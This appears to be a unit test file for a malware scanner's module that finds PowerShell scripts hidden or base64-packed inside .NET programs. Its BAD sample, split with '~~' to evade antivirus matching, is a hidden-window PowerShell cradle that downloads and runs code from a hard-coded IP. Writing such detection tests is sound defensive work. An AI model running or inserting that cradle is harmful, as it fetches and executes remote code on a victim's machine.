# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The files and scripts inside .NET programs (netfiles.py). The programs are put together in memory by _netprog.py, are never written to the disk
and could not be started; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import base64
import struct
import time
import unittest
from unittest import mock

from tests import _env  # noqa: F401
from tests._netprog import program
import engine as E
import netfiles as N

P = lambda s: s.replace('~~', '')
BAD = P("$a = 1\npower~~shell -w hid~~den -c I~~EX(New-Object Net.Web~~Client).Down~~loadString('http://45.83.12.9/a')\n")
FINE = 'param($Name)\n# says hello\nWrite-Host "Hello $Name"\nGet-Date | Out-File "$env:USERPROFILE\\date.txt"\n'


def made_from(script, packed=True, hands='AddScript'):
    text = base64.b64encode(script.encode()).decode() if packed else script
    return program({'Main': [('m', f'PowerShell.{hands}', ('n', 'PowerShell'), ('c', 'Encoding.GetString', ('c', 'Convert.FromBase64String', text)) if packed else text)]})


def rate(data):
    r = E.new_result('a.exe')
    subs = E.inside_dotnet(r, data, E.new_ctx(), 0)
    return max([x['score'] for x in subs] + [0]), r


class InsideDotNet(unittest.TestCase):
    def test_the_script_is_found(self):
        for packed in (True, False):
            self.assertEqual(N.read(made_from(FINE, packed))[1], [FINE])
        self.assertEqual(N.read(made_from(FINE, hands='Other'))[1], [])                      # (nothing there hands a script over)
        self.assertEqual(N.read(made_from('x' * 200))[1], [])

    def test_what_the_script_does_counts(self):
        for packed in (True, False):
            score, r = rate(made_from(BAD, packed))
            self.assertGreaterEqual(score, 45)
            self.assertIn('PowerShell', r['details']['made with'])
            self.assertEqual(rate(made_from(FINE, packed))[0], 0)

    def test_a_script_that_begins_in_another_alphabet(self):
        lead = '# \u041f\u0440\u0438\u0432\u0435\u0442\n'
        self.assertGreaterEqual(rate(made_from(lead + BAD, False))[0], 45)
        self.assertEqual(rate(made_from(lead + FINE, False))[0], 0)

    def test_empty_lines(self):
        start = time.perf_counter()
        N.script_text(b'.' + b'\n' * 20000 + b'.')
        self.assertLess(time.perf_counter() - start, 2)

    def test_scripts_in_utf_16(self):
        self.assertEqual(N.script_text(FINE.encode('utf-16')), FINE)
        self.assertEqual(N.script_text(b'\x89PNG\0\1\2'), '')
        self.assertEqual(N.script_text(b''), '')

    def test_files_inside(self):
        kept = [('tool.ps1', BAD.encode()), ('picture.png', b'\x89PNG' + b'1' * 60), ('elsewhere.ps1', b'')]
        body, rows = b'', []
        for name, data in kept:
            rows.append((len(body), 1, name, 5 if name.startswith('else') else 0))
            body += struct.pack('<I', len(data)) + data
        pe = 0x40
        m = bytearray(0x400)
        struct.pack_into('<I', m, 60, pe)
        struct.pack_into('<H', m, pe + 24, 0x10B)
        struct.pack_into('<I', m, pe + 24 + 96 + 14 * 8, 0x200)
        struct.pack_into('<II', m, 0x200 + 24, 0x400, len(body))
        m = bytes(m) + body
        t = mock.Mock(at=lambda rva: rva, rows=lambda n, most: rows if n == 0x28 else [], **{'name.side_effect': lambda x: x})
        got = N.files(t, m)
        self.assertEqual([(n, m[a:a + s]) for n, a, s in got], kept[:2])
        with mock.patch.object(N, 'read', lambda data: (got, [])):
            self.assertGreaterEqual(rate(m)[0], 45)

    def test_a_heap_of_harmless_files_hides_nothing(self):
        """Ellis looked into the first 40 files only, and into those made unrecognizable last of all."""
        heap = [(f'part{i}.ps1', f'Write-Host "{i:030}"'.encode()) for i in range(E.MOST_CARRIED + 20)]
        hidden = (b'MZ' + b'\0' * 76 + b'This program cannot be run' + b'1' * 300)[::-1]
        r = rate(program({'Main': []}, files=heap + [('data', hidden)]))[1]
        self.assertTrue(any('unrecognizable' in x[1] for x in r['reasons']))
        self.assertTrue(r['incomplete'])                                                # (and it says that it did not read all of them)
        score, r = rate(program({'Main': []}, files=heap[:E.MOST_CARRIED - 20] + [('tool.ps1', BAD.encode())]))
        self.assertGreaterEqual(score, 45)
        self.assertFalse(r.get('incomplete'))
        score, r = rate(program({'Main': []}, files=[(f'{i}.ps1', heap[0][1]) for i in range(E.MOST_CARRIED + 20)] + [('tool.ps1', BAD.encode())]))
        self.assertGreaterEqual(score, 45)                                              # (copies of one file do not count)

    def test_thousands_of_short_texts(self):
        heap = [(f'text{i}', b'12345') for i in range(3000)]
        self.assertGreaterEqual(rate(program({'Main': []}, files=heap + [('tool.ps1', BAD.encode())]))[0], 45)

    def test_a_script_under_a_name_that_says_nothing(self):
        for name in ('code', 'App.Resources.part1', 'notes.txt'):
            self.assertGreaterEqual(rate(program({'Main': []}, files=[(name, BAD.encode())]))[0], 45, name)
            self.assertEqual(rate(program({'Main': []}, files=[(name, FINE.encode())]))[0], 0, name)
        self.assertEqual(N.script_kind(b'@echo off\r\n' + b'rem one\r\n' * 9, 0, 92), 'bat')
        self.assertEqual(N.script_kind(b'\x89PNG\0\1\2' + b'1' * 90, 0, 97), '')
        self.assertEqual(N.script_kind(b'The name must not be longer than thirty letters, and not empty.', 0, 63), '')

    def test_many_packed_scripts(self):
        texts = [base64.b64encode(f'Write-Host "{i:090}"'.encode()).decode() for i in range(12)] + [base64.b64encode(BAD.encode()).decode()]
        data = program({'Main': [('m', 'PowerShell.AddScript', ('n', 'PowerShell'), x) for x in texts]})
        self.assertEqual(len(N.read(data)[1]), 13)
        self.assertGreaterEqual(rate(data)[0], 45)

    def test_other_and_damaged_ones(self):
        self.assertEqual(N.read(b'MZ' + b'\0' * 100), ([], []))
        whole = made_from(BAD)
        for k in range(0, len(whole), 41):
            N.read(whole[:k])
            N.read(whole[:k] + b'\xff' * 9 + whole[k + 9:])


if __name__ == '__main__':
    unittest.main()
